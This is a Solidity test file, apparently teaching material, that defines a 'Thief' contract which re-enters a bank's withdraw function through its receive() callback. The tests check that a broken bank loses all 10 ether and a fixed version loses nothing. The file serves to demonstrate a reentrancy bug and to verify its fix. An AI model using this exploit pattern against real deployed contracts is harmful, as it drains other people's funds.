// SPDX-License-Identifier: MIT
pragma solidity ^0.8.30;

import {Test} from "forge-std/Test.sol";
import {Bank, BrokenBank, FixedBank} from "../src/01-Reentrancy.sol";

contract Thief {
    Bank private immutable bank;

    constructor(Bank bank_) {
        bank = bank_;
    }

    function attack() external payable {
        bank.deposit{value: msg.value}();
        bank.withdraw();
    }

    receive() external payable {
        if (msg.value > 0 && address(bank).balance >= msg.value) bank.withdraw(); // the first withdraw hasn't finished yet
    }
}

contract ReentrancyTest is Test {
    function attack(Bank bank) private returns (uint256 stolen) {
        bank.deposit{value: 10 ether}(); // other people's money
        Thief thief = new Thief(bank);
        thief.attack{value: 1 ether}();
        stolen = address(thief).balance - 1 ether;
        emit log_named_decimal_uint("stolen ether", stolen, 18);
    }

    function test_broken_bank_loses_all_10_ether() public {
        assertEq(attack(new BrokenBank()), 10 ether);
    }

    function test_fixed_bank_loses_nothing() public {
        assertEq(attack(new FixedBank()), 0);
    }
}
